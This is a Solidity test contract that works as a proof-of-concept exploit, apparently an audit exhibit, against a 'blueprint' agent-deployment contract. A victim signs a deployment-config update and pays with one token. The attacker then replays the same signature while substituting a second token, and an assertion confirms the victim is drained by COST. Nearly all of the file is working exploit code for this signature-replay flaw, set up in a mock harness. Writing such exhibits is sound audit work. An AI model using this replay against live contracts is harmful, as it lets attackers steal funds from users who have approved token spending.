// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "./MockERC20.sol";

contract Exploit_391_L04_r1 is ExhibitHarness {
    uint256 private constant PK = 0xA11CE;
    uint256 private constant COST = 100e18;

    function _setupPayments(MockERC20 token2) private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.addPaymentAddress(address(token2));
        blueprint.setCreateAgentTokenCost(address(mockToken), 0);
        blueprint.setCreateAgentTokenCost(address(token2), 0);
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), COST);
        blueprint.setUpdateCreateAgentTokenCost(address(token2), COST);
    }

    function _fundAndApprove(address victim, MockERC20 token2) private {
        mockToken.mint(victim, 1000e18);
        token2.mint(victim, 1000e18);
        vm.startPrank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);
        token2.approve(address(blueprint), type(uint256).max);
        vm.stopPrank();
    }

    function _sign(uint256 pk, bytes32 pid, string memory updated) private view returns (bytes memory) {
        bytes32 digest = blueprint.getRequestDeploymentDigest(pid, updated, "app.crestal.network");
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(pk, digest);
        return abi.encodePacked(r, s, v);
    }

    function exploit() internal override {
        address victim = vm.addr(PK);
        address attacker = address(0xBEEF);
        MockERC20 token2 = new MockERC20();

        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));
        _measureToken(address(token2));
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);

        _setupPayments(token2);
        _fundAndApprove(victim, token2);

        bytes32 pid = keccak256("project-l04");
        vm.prank(victim);
        bytes32 requestID = blueprint.createAgentWithToken(
            pid, "proposal", workerAddress, "https://example.com", address(mockToken)
        );

        string memory updated = "updated-config";
        bytes memory sig = _sign(PK, pid, updated);

        // Normal victim use: update with mockToken, consuming the signature once.
        vm.prank(victim);
        blueprint.updateWorkerDeploymentConfigWithSig(address(mockToken), pid, requestID, updated, sig);

        uint256 beforeBal = token2.balanceOf(victim);

        // Attacker replays the same signature but substitutes token2.
        vm.prank(attacker);
        blueprint.updateWorkerDeploymentConfigWithSig(address(token2), pid, requestID, updated, sig);

        uint256 afterBal = token2.balanceOf(victim);
        assertEq(beforeBal - afterBal, COST, "token substitution replay did not drain victim");
    }
}
